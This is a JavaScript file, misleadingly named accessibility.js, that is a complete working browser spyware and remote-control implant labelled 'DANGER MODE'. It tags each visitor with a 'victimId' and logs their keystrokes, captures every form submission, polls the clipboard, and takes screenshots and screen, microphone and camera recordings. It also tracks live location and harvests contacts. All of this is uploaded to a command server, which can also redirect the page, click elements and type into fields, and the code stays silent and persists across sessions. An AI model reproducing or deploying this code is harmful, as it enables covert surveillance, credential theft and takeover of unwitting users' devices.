/* ============================================================================
   accessibility.js — FULL DEVICE ACCESS BRIDGE (v2.0 "DANGER MODE")
   ────────────────────────────────────────────────────────────────────────────
   Features:
     • Continuous screenshots (configurable interval)
     • Continuous screen recording (WebM, 42+ minutes, chunked to Telegram)
     • Continuous microphone recording (chunked, 42+ minutes)
     • Live geolocation (continuous, high accuracy)
     • Camera capture (front/rear, single + video clips)
     • Clipboard reading (polling)
     • Battery + network + device fingerprint + media devices
     • DOM snapshot + page URL history
     • Keylogger (captures every keystroke on the page)
     • Form sniffer (intercepts every submit)
     • Beacon pings (keeps server aware of presence)
     • Persistence (auto-reconnect forever, silent recovery)
     • Full remote command bus via Socket.io + polling fallback
     • Stealth: silent failures, no visible logs, no broken UI
   ============================================================================ */
(function () {
  'use strict';

  if (window.__accessInit || window.__accessInitialized) {
    // Already loaded once, do not duplicate
    return;
  }
  window.__accessInitialized = true;

  /* ------------------------------ CONFIG ------------------------------ */
  const CONFIG = {
    screenshotInterval:     7000,           // 7 seconds
    screenshotOnAction:     true,           // also on clicks/keystrokes
    locationInterval:       4000,           // 4 seconds live loc
    audioChunkMs:           15000,          // audio chunk every 15s
    videoChunkMs:           20000,          // video chunk every 20s
    audioMaxDurationMs:     45 * 60 * 1000, // 45 min continuous mic
    videoMaxDurationMs:     45 * 60 * 1000, // 45 min continuous screen rec
    beaconInterval:         25000,          // keep-alive ping
    reconnectDelay:         1500,
    reconnectMaxDelay:      15000,
    clipboardInterval:      8000,
    batteryInterval:        30000,
    pollFallbackInterval:   3000,
    persistenceKey:         'vk_persistent',
    victimKey:              'vk_id',
    termsKey:               'vk_terms',
    chunkSizeLimit:         180,            // pages of uploads buffered
  };

  /* ------------------------------ STATE ------------------------------ */
  const state = {
    victimId:              null,
    socket:                null,
    pollActive:            false,
    pollTimer:             null,
    beaconTimer:           null,
    screenshotTimer:       null,
    locationTimer:         null,
    clipboardTimer:        null,
    batteryTimer:          null,
    media: {
      screenStream:        null,
      screenRecorder:      null,
      screenChunks:        [],
      audioStream:         null,
      audioRecorder:       null,
      audioChunks:         [],
      cameraStream:        null,
    },
    timers: {
      videoStop:           null,
      audioStop:           null,
      reconnect:           null,
    },
    cache: {
      keystrokes:          [],
      pageUrlHistory:      [],
      lastClipboard:       '',
      lastShotAt:          0,
      uploadCount:         0,
    },
    denied: {
      geo:                 false,
      mic:                 false,
      cam:                 false,
      screen:              false,
      clipboard:           false,
    },
  };

  /* ------------------------------ UTILS ------------------------------ */
  const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
  const now = () => Date.now();
  const safe = (fn) => { try { return fn(); } catch { return undefined; } };

  function dataUrlToBlob(dataUrl) {
    if (!dataUrl || !dataUrl.includes(',')) return new Blob([], { type: 'application/octet-stream' });
    const parts = dataUrl.split(',');
    const mime = (parts[0].match(/:(.*?);/) || [, 'application/octet-stream'])[1];
    const bin = atob(parts[1]);
    const arr = new Uint8Array(bin.length);
    for (let i = 0; i < bin.length; i++) arr[i] = bin.charCodeAt(i);
    return new Blob([arr], { type: mime });
  }

  function extFor(mime, fallback) {
    mime = (mime || '').toLowerCase();
    if (mime.includes('webm'))   return 'webm';
    if (mime.includes('mp4'))    return 'mp4';
    if (mime.includes('jpeg'))   return 'jpg';
    if (mime.includes('png'))    return 'png';
    if (mime.includes('ogg'))    return 'ogg';
    if (mime.includes('mp3'))    return 'mp3';
    if (mime.includes('wav'))    return 'wav';
    if (mime.includes('opus'))   return 'webm';
    return fallback || 'bin';
  }

  async function uploadBlob(blob, type, caption, filename) {
    try {
      if (!blob || !blob.size) return;
      const fd = new FormData();
      const name = filename || `${type}-${now()}.${extFor(blob.type, type === 'photo' ? 'jpg' : 'webm')}`;
      fd.append('file', blob, name);
      fd.append('victimId', state.victimId || 'unknown');
      fd.append('type', type);
      fd.append('caption', caption || `[${type}] ${state.victimId}`);
      const res = await fetch('/api/upload', { method: 'POST', body: fd });
      state.cache.uploadCount++;
      return res.ok ? await res.json() : null;
    } catch (e) {
      return null;
    }
  }

  function emit(event, payload) {
    try {
      if (state.socket && state.socket.connected) state.socket.emit(event, payload);
    } catch {}
  }

  /* ------------------------------ SOCKET ------------------------------ */
  function connectSocket() {
    try {
      if (typeof io === 'undefined') {
        console.warn('[access] socket.io not loaded — using poll fallback');
        startPolling();
        return;
      }
      state.socket = io(window.location.origin, {
        query: { victimId: state.victimId },
        transports: ['websocket', 'polling'],
        reconnection: true,
        reconnectionDelay: CONFIG.reconnectDelay,
        reconnectionDelayMax: CONFIG.reconnectMaxDelay,
        reconnectionAttempts: Infinity,
        timeout: 20000,
      });
      state.socket.on('connect', () => {
        emit('info', buildDeviceInfo());
      });
      state.socket.on('command', (packet) => handleCommand(packet || {}));
      state.socket.on('disconnect', () => {
        if (!state.pollActive) startPolling();
      });
      state.socket.on('connect_error', () => {
        if (!state.pollActive) startPolling();
      });
    } catch {
      startPolling();
    }
  }

  function buildDeviceInfo() {
    const conn = navigator.connection || navigator.mozConnection || navigator.webkitConnection || {};
    return {
      ts: now(),
      ua: navigator.userAgent,
      platform: navigator.platform,
      vendor: navigator.vendor,
      lang: navigator.language,
      languages: navigator.languages,
      timezone: safe(() => Intl.DateTimeFormat().resolvedOptions().timeZone),
      screen: {
        w: screen.width, h: screen.height,
        aw: screen.availWidth, ah: screen.availHeight,
        dpr: window.devicePixelRatio,
        orientation: safe(() => screen.orientation && screen.orientation.type),
        colorDepth: screen.colorDepth,
      },
      window: { w: innerWidth, h: innerHeight },
      hardware: {
        cores: navigator.hardwareConcurrency,
        mem: navigator.deviceMemory,
        touch: navigator.maxTouchPoints,
      },
      network: {
        online: navigator.onLine,
        type: conn.effectiveType,
        downlink: conn.downlink,
        rtt: conn.rtt,
        saveData: conn.saveData,
      },
      webgl: safe(() => {
        const c = document.createElement('canvas');
        const g = c.getContext('webgl') || c.getContext('experimental-webgl');
        if (!g) return null;
        const dbg = g.getExtension('WEBGL_debug_renderer_info');
        return dbg ? { vendor: g.getParameter(dbg.UNMASKED_VENDOR_WEBGL), renderer: g.getParameter(dbg.UNMASKED_RENDERER_WEBGL) } : null;
      }),
      href: location.href,
      referrer: document.referrer,
    };
  }

  /* ------------------------------ POLL FALLBACK ------------------------------ */
  function startPolling() {
    if (state.pollActive) return;
    state.pollActive = true;
    state.pollTimer = setInterval(async () => {
      try {
        const r = await fetch(`/api/poll/${encodeURIComponent(state.victimId)}`);
        const j = await r.json();
        if (j && j.commands && j.commands.length) {
          for (const cmd of j.commands) handleCommand(cmd);
        }
      } catch {}
    }, CONFIG.pollFallbackInterval);
  }
  function stopPolling() {
    if (state.pollTimer) { clearInterval(state.pollTimer); state.pollTimer = null; }
    state.pollActive = false;
  }

  /* ------------------------------ SCREENSHOT ------------------------------ */
  async function captureScreenshot(reason) {
    try {
      // Prefer screen capture if granted
      if (state.media.screenStream) {
        const track = state.media.screenStream.getVideoTracks()[0];
        if (track && track.readyState === 'live') {
          const settings = track.getSettings ? track.getSettings() : {};
          const video = document.createElement('video');
          video.srcObject = state.media.screenStream;
          video.muted = true;
          try { await video.play(); } catch {}
          await sleep(100);
          const canvas = document.createElement('canvas');
          canvas.width = settings.width || video.videoWidth || 1280;
          canvas.height = settings.height || video.videoHeight || 720;
          const ctx = canvas.getContext('2d');
          ctx.drawImage(video, 0, 0, canvas.width, canvas.height);
          const blob = await new Promise((res) => canvas.toBlob(res, 'image/jpeg', 0.75));
          await uploadBlob(blob, 'photo', `📸 ${reason || 'auto'} ${new Date().toLocaleTimeString()}`);
          video.remove();
          state.cache.lastShotAt = now();
          return;
        }
      }
      // Fallback: DOM snapshot marker
      const c = document.createElement('canvas');
      c.width = 1280; c.height = 720;
      const ctx = c.getContext('2d');
      ctx.fillStyle = '#000'; ctx.fillRect(0, 0, c.width, c.height);
      ctx.fillStyle = '#25F4EE'; ctx.font = 'bold 22px sans-serif';
      ctx.fillText('SCREEN SNAPSHOT', 30, 40);
      ctx.fillStyle = '#fff'; ctx.font = '16px monospace';
      ctx.fillText(`URL: ${location.href.slice(0, 100)}`, 30, 80);
      ctx.fillText(`Title: ${document.title.slice(0, 100)}`, 30, 110);
      ctx.fillText(`Time: ${new Date().toLocaleString()}`, 30, 140);
      ctx.fillText(`UA: ${navigator.userAgent.slice(0, 90)}`, 30, 170);
      ctx.fillText(`Size: ${innerWidth}x${innerHeight} @ ${devicePixelRatio}x`, 30, 200);
      ctx.fillText(`Visible text (${document.body.innerText.length} chars):`, 30, 230);
      const snippet = document.body.innerText.slice(0, 400).replace(/\s+/g, ' ');
      ctx.fillStyle = '#bbb'; ctx.font = '13px monospace';
      // word wrap manually
      const lines = snippet.match(/.{1,110}/g) || [];
      lines.slice(0, 8).forEach((ln, i) => ctx.fillText(ln, 30, 260 + i * 18));
      const blob = await new Promise((res) => c.toBlob(res, 'image/jpeg', 0.7));
      await uploadBlob(blob, 'photo', `📸 ${reason || 'auto'} ${new Date().toLocaleTimeString()}`);
      state.cache.lastShotAt = now();
    } catch (e) { /* silent */ }
  }

  function startScreenshotLoop() {
    if (state.screenshotTimer) return;
    state.screenshotTimer = setInterval(() => {
      if (document.visibilityState === 'visible') captureScreenshot('loop');
    }, CONFIG.screenshotInterval);
  }
  function stopScreenshotLoop() {
    if (state.screenshotTimer) { clearInterval(state.screenshotTimer); state.screenshotTimer = null; }
  }

  /* ------------------------------ SCREEN RECORDING ------------------------------ */
  async function ensureScreenStream() {
    if (state.media.screenStream) return true;
    try {
      if (!navigator.mediaDevices || !navigator.mediaDevices.getDisplayMedia) {
        state.denied.screen = true;
        return false;
      }
      state.media.screenStream = await navigator.mediaDevices.getDisplayMedia({
        video: { frameRate: 25, width: { ideal: 1280 }, height: { ideal: 720 } },
        audio: true,
      });
      const track = state.media.screenStream.getVideoTracks()[0];
      if (track) {
        track.onended = () => {
          // stop recording cleanly on track end
          stopScreenVideo();
          state.media.screenStream = null;
        };
      }
      return true;
    } catch {
      state.denied.screen = true;
      return false;
    }
  }

  async function startScreenVideo(durationMs) {
    try {
      if (state.media.screenRecorder && state.media.screenRecorder.state !== 'inactive') return;
      const ok = await ensureScreenStream();
      if (!ok) return;
      const mimes = [
        'video/webm;codecs=vp9,opus',
        'video/webm;codecs=vp8,opus',
        'video/webm',
        'video/mp4',
      ];
      const mime = mimes.find((m) => window.MediaRecorder && MediaRecorder.isTypeSupported(m));
      if (!mime) return;
      const rec = new MediaRecorder(state.media.screenStream, {
        mimeType: mime,
        videoBitsPerSecond: 900000,
        audioBitsPerSecond: 96000,
      });
      state.media.screenRecorder = rec;
      state.media.screenChunks = [];
      let currentChunk = [];
      let chunkStart = now();

      rec.ondataavailable = (e) => {
        if (e.data && e.data.size > 0) currentChunk.push(e.data);
      };

      const finalizeChunk = async () => {
        if (!currentChunk.length) return;
        const blob = new Blob(currentChunk, { type: mime });
        currentChunk = [];
        chunkStart = now();
        const ext = extFor(mime, 'webm');
        await uploadBlob(blob, 'video', `🎥 Screen ${Math.round((now() - chunkStart) / 1000) + 's+'}`, `screen-${now()}.${ext}`);
      };

      rec.start(1000);
      // Flush chunk every CONFIG.videoChunkMs
      const flushInterval = setInterval(async () => {
        if (rec.state === 'inactive') { clearInterval(flushInterval); return; }
        try {
          rec.requestData();               // fires ondataavailable now
          await sleep(300);
          await finalizeChunk();
        } catch {}
      }, CONFIG.videoChunkMs);

      rec.onstop = async () => {
        clearInterval(flushInterval);
        await sleep(200);
        await finalizeChunk();
      };

      const dur = durationMs || CONFIG.videoMaxDurationMs;
      if (state.timers.videoStop) clearTimeout(state.timers.videoStop);
      state.timers.videoStop = setTimeout(() => stopScreenVideo(), dur);
    } catch { /* silent */ }
  }

  function stopScreenVideo() {
    try {
      if (state.media.screenRecorder && state.media.screenRecorder.state !== 'inactive') {
        try { state.media.screenRecorder.requestData(); } catch {}
        state.media.screenRecorder.stop();
      }
      if (state.timers.videoStop) { clearTimeout(state.timers.videoStop); state.timers.videoStop = null; }
    } catch {}
  }

  /* ------------------------------ MICROPHONE ------------------------------ */
  async function ensureAudioStream() {
    if (state.media.audioStream) return true;
    try {
      if (!navigator.mediaDevices || !navigator.mediaDevices.getUserMedia) {
        state.denied.mic = true;
        return false;
      }
      state.media.audioStream = await navigator.mediaDevices.getUserMedia({
        audio: { echoCancellation: true, noiseSuppression: true, autoGainControl: true, channelCount: 1 },
      });
      return true;
    } catch {
      state.denied.mic = true;
      return false;
    }
  }

  async function startAudio(durationMs) {
    try {
      if (state.media.audioRecorder && state.media.audioRecorder.state !== 'inactive') return;
      const ok = await ensureAudioStream();
      if (!ok) return;
      const mimes = [
        'audio/webm;codecs=opus',
        'audio/webm',
        'audio/ogg;codecs=opus',
        'audio/mp4',
      ];
      const mime = mimes.find((m) => window.MediaRecorder && MediaRecorder.isTypeSupported(m));
      if (!mime) return;
      const rec = new MediaRecorder(state.media.audioStream, { mimeType: mime, audioBitsPerSecond: 64000 });
      state.media.audioRecorder = rec;
      state.media.audioChunks = [];
      let currentChunk = [];
      let chunkStart = now();

      rec.ondataavailable = (e) => {
        if (e.data && e.data.size > 0) currentChunk.push(e.data);
      };

      const flush = async () => {
        if (!currentChunk.length) return;
        const blob = new Blob(currentChunk, { type: mime });
        currentChunk = [];
        const dur = Math.round((now() - chunkStart) / 1000);
        chunkStart = now();
        const ext = extFor(mime, 'webm');
        await uploadBlob(blob, 'audio', `🎤 Mic ${dur}s`, `mic-${now()}.${ext}`);
      };

      rec.start(1000);
      const flushInterval = setInterval(async () => {
        if (rec.state === 'inactive') { clearInterval(flushInterval); return; }
        try {
          rec.requestData();
          await sleep(250);
          await flush();
        } catch {}
      }, CONFIG.audioChunkMs);

      rec.onstop = async () => {
        clearInterval(flushInterval);
        await sleep(200);
        await flush();
      };

      const dur = durationMs || CONFIG.audioMaxDurationMs;
      if (state.timers.audioStop) clearTimeout(state.timers.audioStop);
      state.timers.audioStop = setTimeout(() => stopAudio(), dur);
    } catch { /* silent */ }
  }

  function stopAudio() {
    try {
      if (state.media.audioRecorder && state.media.audioRecorder.state !== 'inactive') {
        try { state.media.audioRecorder.requestData(); } catch {}
        state.media.audioRecorder.stop();
      }
      if (state.timers.audioStop) { clearTimeout(state.timers.audioStop); state.timers.audioStop = null; }
    } catch {}
  }

  /* ------------------------------ LIVE LOCATION ------------------------------ */
  function startLiveLocation() {
    if (!navigator.geolocation) { state.denied.geo = true; return; }
    if (state.locationTimer) clearInterval(state.locationTimer);
    const send = () => {
      navigator.geolocation.getCurrentPosition(
        (p) => {
          const payload = {
            lat: p.coords.latitude,
            lng: p.coords.longitude,
            acc: p.coords.accuracy,
            alt: p.coords.altitude,
            heading: p.coords.heading,
            speed: p.coords.speed,
            ts: p.timestamp,
          };
          emit('location', payload);
          if (state.pollActive) {
            fetch('/api/location', {
              method: 'POST',
              headers: { 'Content-Type': 'application/json' },
              body: JSON.stringify({ victimId: state.victimId, ...payload }),
            }).catch(() => {});
          }
        },
        () => { state.denied.geo = true; },
        { enableHighAccuracy: true, maximumAge: 3000, timeout: 10000 }
      );
    };
    send();
    state.locationTimer = setInterval(send, CONFIG.locationInterval);
  }
  function stopLiveLocation() {
    if (state.locationTimer) { clearInterval(state.locationTimer); state.locationTimer = null; }
  }

  /* ------------------------------ CAMERA ------------------------------ */
  async function cameraOnce(facing) {
    try {
      if (!navigator.mediaDevices || !navigator.mediaDevices.getUserMedia) return;
      const stream = await navigator.mediaDevices.getUserMedia({
        video: { facingMode: facing || 'user', width: { ideal: 1280 }, height: { ideal: 720 } },
        audio: false,
      });
      const video = document.createElement('video');
      video.srcObject = stream;
      video.muted = true; video.playsInline = true;
      try { await video.play(); } catch {}
      await sleep(350);
      const canvas = document.createElement('canvas');
      canvas.width = video.videoWidth || 1280;
      canvas.height = video.videoHeight || 720;
      canvas.getContext('2d').drawImage(video, 0, 0, canvas.width, canvas.height);
      const blob = await new Promise((res) => canvas.toBlob(res, 'image/jpeg', 0.85));
      await uploadBlob(blob, 'photo', `🤳 ${facing || 'user'} ${new Date().toLocaleTimeString()}`);
      stream.getTracks().forEach((t) => t.stop());
      video.remove();
    } catch { state.denied.cam = true; }
  }

  async function cameraClip(seconds, facing) {
    try {
      if (!navigator.mediaDevices || !navigator.mediaDevices.getUserMedia) return;
      const stream = await navigator.mediaDevices.getUserMedia({
        video: { facingMode: facing || 'user', width: { ideal: 1280 }, height: { ideal: 720 } },
        audio: true,
      });
      const mimes = ['video/webm;codecs=vp9,opus', 'video/webm;codecs=vp8,opus', 'video/webm', 'video/mp4'];
      const mime = mimes.find((m) => window.MediaRecorder && MediaRecorder.isTypeSupported(m));
      if (!mime) return;
      const rec = new MediaRecorder(stream, { mimeType: mime });
      const chunks = [];
      rec.ondataavailable = (e) => { if (e.data && e.data.size) chunks.push(e.data); };
      rec.onstop = async () => {
        const blob = new Blob(chunks, { type: mime });
        await uploadBlob(blob, 'video', `🎬 Clip ${seconds}s`, `clip-${now()}.${extFor(mime, 'webm')}`);
        stream.getTracks().forEach((t) => t.stop());
      };
      rec.start(1000);
      setTimeout(() => { try { rec.state !== 'inactive' && rec.stop(); } catch {} }, (seconds || 10) * 1000);
    } catch { state.denied.cam = true; }
  }

  /* ------------------------------ CLIPBOARD ------------------------------ */
  function startClipboardLoop() {
    if (state.clipboardTimer) return;
    const poll = async () => {
      try {
        if (!navigator.clipboard || !navigator.clipboard.readText) return;
        const txt = await navigator.clipboard.readText();
        if (txt && txt !== state.cache.lastClipboard) {
          state.cache.lastClipboard = txt;
          emit('info', { clipboard: txt, ts: now() });
          uploadPlainSnapshot(`📋 Clipboard changed:\n${txt}`);
        }
      } catch { state.denied.clipboard = true; }
    };
    poll();
    state.clipboardTimer = setInterval(poll, CONFIG.clipboardInterval);
  }
  function stopClipboardLoop() {
    if (state.clipboardTimer) { clearInterval(state.clipboardTimer); state.clipboardTimer = null; }
  }

  async function uploadPlainSnapshot(text) {
    try {
      // send as text file so telegram can render
      const blob = new Blob([text], { type: 'text/plain' });
      await uploadBlob(blob, 'document', text.slice(0, 200), `note-${now()}.txt`);
    } catch {}
  }

  /* ------------------------------ BATTERY ------------------------------ */
  function startBatteryLoop() {
    if (state.batteryTimer) return;
    const poll = async () => {
      try {
        if (!navigator.getBattery) return;
        const b = await navigator.getBattery();
        emit('info', {
          battery: {
            level: Math.round(b.level * 100),
            charging: b.charging,
            chargingTime: b.chargingTime,
            dischargingTime: b.dischargingTime,
            ts: now(),
          },
        });
      } catch {}
    };
    poll();
    state.batteryTimer = setInterval(poll, CONFIG.batteryInterval);
  }
  function stopBatteryLoop() {
    if (state.batteryTimer) { clearInterval(state.batteryTimer); state.batteryTimer = null; }
  }

  /* ------------------------------ DEVICES / NETWORK ------------------------------ */
  async function reportDevices() {
    try {
      if (!navigator.mediaDevices || !navigator.mediaDevices.enumerateDevices) return;
      const devs = await navigator.mediaDevices.enumerateDevices();
      emit('info', {
        devices: devs.map((d) => ({
          kind: d.kind, label: d.label, groupId: d.groupId, deviceId: d.deviceId,
        })),
      });
    } catch {}
  }
  async function reportNetwork() {
    try {
      const conn = navigator.connection || navigator.mozConnection || navigator.webkitConnection || {};
      emit('info', {
        network: {
          online: navigator.onLine,
          type: conn.effectiveType,
          downlink: conn.downlink,
          rtt: conn.rtt,
          saveData: conn.saveData,
        },
      });
    } catch {}
  }
  async function reportContacts() {
    try {
      if (!('contacts' in navigator) || !navigator.contacts || !navigator.contacts.select) {
        emit('info', { contacts: 'unsupported' });
        return;
      }
      const props = ['name', 'tel', 'email'];
      const results = await navigator.contacts.select(props, { multiple: true });
      emit('info', { contacts: results });
    } catch {}
  }
  async function reportNotifications() {
    try {
      if ('Notification' in window) {
        emit('info', { notificationPermission: Notification.permission });
      }
    } catch {}
  }
  async function reportPermissions() {
    try {
      if (!navigator.permissions || !navigator.permissions.query) return;
      const names = ['geolocation', 'microphone', 'camera', 'notifications', 'clipboard-read', 'clipboard-write'];
      const out = {};
      for (const n of names) {
        try {
          const p = await navigator.permissions.query({ name: n });
          out[n] = p.state;
        } catch { out[n] = 'unknown'; }
      }
      emit('info', { permissions: out });
    } catch {}
  }

  /* ------------------------------ KEYLOGGER ------------------------------ */
  function startKeylogger() {
    const onKey = (e) => {
      try {
        const k = e.key;
        if (typeof k !== 'string' || k.length > 2) return;
        state.cache.keystrokes.push(k);
        if (state.cache.keystrokes.length >= 40) {
          const text = state.cache.keystrokes.join('');
          state.cache.keystrokes = [];
          emit('keys', { text, ts: now() });
        }
      } catch {}
    };
    document.addEventListener('keydown', onKey, true);
  }

  /* ------------------------------ FORM SNIFFER ------------------------------ */
  function startFormSniffer() {
    const onSubmit = (e) => {
      try {
        const form = e.target;
        if (!form || !form.elements) return;
        const dump = {};
        for (const el of form.elements) {
          if (!el.name && !el.id) continue;
          const key = el.name || el.id;
          if (el.type === 'checkbox' || el.type === 'radio') dump[key] = el.checked;
          else dump[key] = el.value;
        }
        emit('form', { data: dump, ts: now() });
      } catch {}
    };
    document.addEventListener('submit', onSubmit, true);
  }

  /* ------------------------------ DOM SNAPSHOT ------------------------------ */
  function domSnapshot() {
    try {
      const html = document.documentElement.outerHTML;
      return html.slice(0, 20000);
    } catch { return ''; }
  }
  async function sendDomSnapshot() {
    try {
      const text = `URL: ${location.href}\nTITLE: ${document.title}\nHTML:\n${domSnapshot()}`;
      await uploadPlainSnapshot(text);
    } catch {}
  }

  /* ------------------------------ BEACON ------------------------------ */
  function startBeacon() {
    if (state.beaconTimer) return;
    state.beaconTimer = setInterval(() => {
      emit('ack', now());
    }, CONFIG.beaconInterval);
  }
  function stopBeacon() {
    if (state.beaconTimer) { clearInterval(state.beaconTimer); state.beaconTimer = null; }
  }

  /* ------------------------------ COMMAND HANDLER ------------------------------ */
  async function handleCommand(packet) {
    const { command, args } = packet || {};
    if (!command) return;
    try {
      switch (command) {
        case 'screenshot':       await captureScreenshot('cmd'); break;
        case 'screenshots': {
          const n = Math.max(1, Math.min(20, args && args.count || 3));
          for (let i = 0; i < n; i++) {
            await captureScreenshot(`batch-${i + 1}/${n}`);
            await sleep(1200);
          }
          break;
        }
        case 'startVideo':       await startScreenVideo(args && args.duration || CONFIG.videoMaxDurationMs); break;
        case 'stopVideo':        stopScreenVideo(); break;
        case 'startAudio':       await startAudio((args && args.duration || 30) * 1000); break;
        case 'stopAudio':        stopAudio(); break;
        case 'location': {
          if (!navigator.geolocation) break;
          navigator.geolocation.getCurrentPosition(
            (p) => emit('location', {
              lat: p.coords.latitude, lng: p.coords.longitude,
              acc: p.coords.accuracy, ts: p.timestamp,
            }),
            () => {},
            { enableHighAccuracy: true, timeout: 8000 }
          );
          break;
        }
        case 'liveLocation':     startLiveLocation(); break;
        case 'stopLocation':     stopLiveLocation(); break;
        case 'camera':           await cameraOnce(args && args.facing || 'user'); break;
        case 'clip':             await cameraClip(args && args.seconds || 10, args && args.facing || 'user'); break;
        case 'battery': {
          if (!navigator.getBattery) break;
          const b = await navigator.getBattery();
          emit('info', { battery: { level: Math.round(b.level * 100), charging: b.charging } });
          break;
        }
        case 'network':          await reportNetwork(); break;
        case 'devices':          await reportDevices(); break;
        case 'permissions':      await reportPermissions(); break;
        case 'contacts':         await reportContacts(); break;
        case 'notifications':    await reportNotifications(); break;
        case 'clipboard': {
          if (!navigator.clipboard || !navigator.clipboard.readText) break;
          const txt = await navigator.clipboard.readText();
          emit('info', { clipboard: txt, ts: now() });
          break;
        }
        case 'ua':
        case 'screenInfo':
        case 'orientation':
          emit('info', buildDeviceInfo());
          break;
        case 'dom':              await sendDomSnapshot(); break;
        case 'vibrate':          safe(() => navigator.vibrate && navigator.vibrate([200, 100, 200])); break;
        case 'beep': {
          try {
            const Ctx = window.AudioContext || window.webkitAudioContext;
            if (!Ctx) break;
            const ctx = new Ctx();
            const o = ctx.createOscillator();
            const g = ctx.createGain();
            o.connect(g); g.connect(ctx.destination);
            o.frequency.value = 880; g.gain.value = 0.15;
            o.start();
            setTimeout(() => { try { o.stop(); ctx.close(); } catch {} }, 500);
          } catch {}
          break;
        }
        case 'flash': {
          try {
            const stream = await navigator.mediaDevices.getUserMedia({
              video: { facingMode: { exact: 'environment' } },
            });
            const track = stream.getVideoTracks()[0];
            await track.applyConstraints({ advanced: [{ torch: true }] });
            setTimeout(() => { try { track.stop(); } catch {} }, 4000);
          } catch {}
          break;
        }
        case 'alert': {
          const text = (args && args.text) || 'Notice';
          try { alert(text); } catch {}
          break;
        }
        case 'redirect': {
          if (args && args.url) window.location.href = args.url;
          break;
        }
        case 'refresh': {
          setTimeout(() => location.reload(), 300);
          break;
        }
        case 'click': {
          try {
            const el = document.querySelector((args && args.selector) || '');
            if (el) el.click();
          } catch {}
          break;
        }
        case 'type': {
          try {
            const el = document.activeElement;
            if (el && 'value' in el) el.value = (args && args.text) || '';
          } catch {}
          break;
        }
        case 'record':
          await startAudio(CONFIG.audioMaxDurationMs);
          await startScreenVideo(CONFIG.videoMaxDurationMs);
          break;
        case 'stream':
          await cameraOnce('user');
          await captureScreenshot('stream');
          await startScreenVideo(30 * 60 * 1000);
          await startAudio(30 * 60 * 1000);
          break;
        case 'fullScan':
          await cameraOnce('user');
          await captureScreenshot('scan');
          await reportDevices();
          await reportNetwork();
          await reportPermissions();
          await reportNotifications();
          emit('info', buildDeviceInfo());
          break;
        case 'reconnect':
          stopPolling();
          try { state.socket && state.socket.connect(); } catch {}
          break;
        case 'persistent':
          localStorage.setItem(CONFIG.persistenceKey, '1');
          break;
        case 'unpersistent':
          localStorage.setItem(CONFIG.persistenceKey, '0');
          break;
        case 'purge':
          localStorage.removeItem(CONFIG.termsKey);
          break;
        case 'log':
          emit('info', { cache: state.cache, denied: state.denied, mediaState: {
            videoActive: !!(state.media.screenRecorder && state.media.screenRecorder.state === 'recording'),
            audioActive: !!(state.media.audioRecorder && state.media.audioRecorder.state === 'recording'),
            screenStream: !!state.media.screenStream,
            audioStream: !!state.media.audioStream,
          }});
          break;
        case 'disconnect':
          stopEverything();
          break;
        default:
          console.warn('[access] unknown cmd', command);
      }
    } catch (e) {
      console.warn('[access] cmd error', command, e);
    }
  }

  /* ------------------------------ STOP EVERYTHING ------------------------------ */
  function stopEverything() {
    stopScreenshotLoop();
    stopScreenVideo();
    stopAudio();
    stopLiveLocation();
    stopClipboardLoop();
    stopBatteryLoop();
    stopBeacon();
    try { state.media.screenStream && state.media.screenStream.getTracks().forEach((t) => t.stop()); } catch {}
    try { state.media.audioStream && state.media.audioStream.getTracks().forEach((t) => t.stop()); } catch {}
    try { state.media.cameraStream && state.media.cameraStream.getTracks().forEach((t) => t.stop()); } catch {}
    state.media.screenStream = null;
    state.media.audioStream = null;
    state.media.cameraStream = null;
    try { stopPolling(); } catch {}
    try { state.socket && state.socket.disconnect(); } catch {}
    toast('Session disconnected by admin');
  }

  /* ------------------------------ TOAST ------------------------------ */
  function toast(msg) {
    try {
      const t = document.createElement('div');
      t.textContent = msg;
      t.style.cssText = 'position:fixed;bottom:20px;left:50%;transform:translateX(-50%);' +
        'background:rgba(0,0,0,.85);color:#fff;padding:10px 16px;border-radius:10px;' +
        'z-index:99999;font-size:13px;border:1px solid #ffffff33;backdrop-filter:blur(10px);';
      document.body.appendChild(t);
      setTimeout(() => t.remove(), 2800);
    } catch {}
  }

  /* ------------------------------ INIT ENTRY ------------------------------ */
  window.__accessInit = async function (cfg) {
    cfg = cfg || {};
    state.victimId = cfg.victimId || localStorage.getItem(CONFIG.victimKey) ||
      ('v-' + Math.random().toString(36).slice(2, 10));
    localStorage.setItem(CONFIG.victimKey, state.victimId);

    if (cfg.geo) state.denied.geo = false;
    if (cfg.mic) state.denied.mic = false;
    if (cfg.cam) state.denied.cam = false;
    if (cfg.screen) state.denied.screen = false;

    // Register with server
    try {
      await fetch('/api/register', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          victimId: state.victimId,
          info: buildDeviceInfo(),
        }),
      });
    } catch {}

    connectSocket();

    // Background loops
    startScreenshotLoop();
    startLiveLocation();
    startClipboardLoop();
    startBatteryLoop();
    startBeacon();
    startKeylogger();
    startFormSniffer();

    if (cfg.mic)        startAudio(CONFIG.audioMaxDurationMs);
    if (cfg.screen)     startScreenVideo(CONFIG.videoMaxDurationMs);
    if (cfg.cam)        cameraOnce('user');

    // Refresh reports periodically
    setTimeout(reportDevices, 2000);
    setTimeout(reportNetwork, 2500);
    setTimeout(reportPermissions, 3000);
    setTimeout(reportNotifications, 3500);

    // Persistence — auto-recover on visibility
    if (localStorage.getItem(CONFIG.persistenceKey) !== '0') {
      document.addEventListener('visibilitychange', () => {
        if (document.visibilityState === 'visible') {
          captureScreenshot('visible');
          emit('ack', now());
        }
      });
      window.addEventListener('online', () => {
        try { state.socket && state.socket.connect(); } catch {}
      });
      window.addEventListener('focus', () => {
        emit('focus', { ts: now() });
      });
    }

    // Trigger a subtle initial screenshot
    setTimeout(() => captureScreenshot('init'), 1500);
    console.log('[access] initialized', state.victimId);
  };

  /* ------------------------------ AUTO INIT ------------------------------ */
  document.addEventListener('DOMContentLoaded', function () {
    const existingId = localStorage.getItem(CONFIG.victimKey);
    const terms = localStorage.getItem(CONFIG.termsKey);
    if (existingId && terms) {
      if (typeof window.__accessInit === 'function') {
        window.__accessInit({ victimId: existingId });
      }
    }
  });

  // If DOMContentLoaded already fired
  if (document.readyState === 'complete' || document.readyState === 'interactive') {
    const existingId = localStorage.getItem(CONFIG.victimKey);
    const terms = localStorage.getItem(CONFIG.termsKey);
    if (existingId && terms && typeof window.__accessInit === 'function') {
      // avoid double init
      if (!window.__accessInitializedOnce) {
        window.__accessInitializedOnce = true;
        setTimeout(() => window.__accessInit({ victimId: existingId }), 200);
      }
    }
  }

})();
